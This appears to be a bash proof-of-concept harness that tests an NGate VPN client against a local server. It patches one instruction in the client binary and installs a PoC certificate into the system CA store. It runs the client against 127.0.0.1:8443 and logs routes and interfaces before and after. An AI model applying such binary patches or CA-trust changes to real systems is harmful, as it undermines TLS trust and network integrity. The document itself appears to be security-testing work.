#!/bin/bash
apt-get update -qq && apt-get install -y -qq libglib2.0-0 libfontconfig1 iproute2 iputils-ping ca-certificates python3 binutils > /dev/null 2>&1
echo LAB_SETUP_DONE
mkdir -p /tmp/lab
cp arm64/console/opt/cprongate/ngateconsoleclient /tmp/lab/ngateconsoleclient
cp arm64/tun/opt/cprongate/ngatetun /tmp/lab/ngatetun
chmod +x /tmp/lab/*
python3 - <<'PY'
p="/tmp/lab/ngateconsoleclient"
d=bytearray(open(p,"rb").read())
off=0x154694  # .text VMA==file off, strb w4,[x3,#239]
print("before:", d[off:off+4].hex())
assert d[off:off+4]==bytes.fromhex("6403bc39"), d[off:off+4].hex()
d[off:off+4]=bytes.fromhex("7f03bc39")  # strb wzr,[x3,#239]
open(p,"wb").write(bytes(d))
print("patched OK, after:", open(p,"rb").read()[off:off+4].hex())
PY
objdump -d --start-address=0x154680 --stop-address=0x1546a0 /tmp/lab/ngateconsoleclient | head -n 20
cp /work/server.crt /usr/local/share/ca-certificates/poc.crt
update-ca-certificates 2>&1 | tail -n 1
nohup python3 /work/poc_server.py --host 127.0.0.1 --host-pub 127.0.0.1 --port 8443 --cert /work/server.crt --key /work/server.key > /tmp/poc_server.log 2>&1 &
sleep 2
/tmp/lab/ngatetun -v -v > /tmp/ngatetun.log 2>&1 &
sleep 2
printf 'url=https://127.0.0.1:8443\nusername=test\npassword=test\nverbose=5\nkeepSession=false\n' > /tmp/test.ini
echo "--- route before ---"
ip route get 192.168.100.1 2>&1 | head -n 3
timeout 45 /tmp/lab/ngateconsoleclient -c /tmp/test.ini -v -v --non-interactive > /tmp/client.log 2>&1; echo "CLIENT_EXIT:$?"
echo "===== key client lines ====="
grep -a -E "Authorizing|Gateway config|Can't create|Dynamic tunnel|websocket|WebSocket|TUN|tunnel|interface|Configured|route|Route|DNS|GOST|Login|login|SessionId|refresh|Refresh|Cookie|cookie" /tmp/client.log | head -n 60
echo "===== server log ====="
cat /tmp/poc_server.log | head -n 40
echo "===== ip addr ====="
ip addr show | head -n 40
echo "===== ip route ====="
ip route show | head -n 20
echo "--- route after ---"
ip route get 192.168.100.1 2>&1 | head -n 3
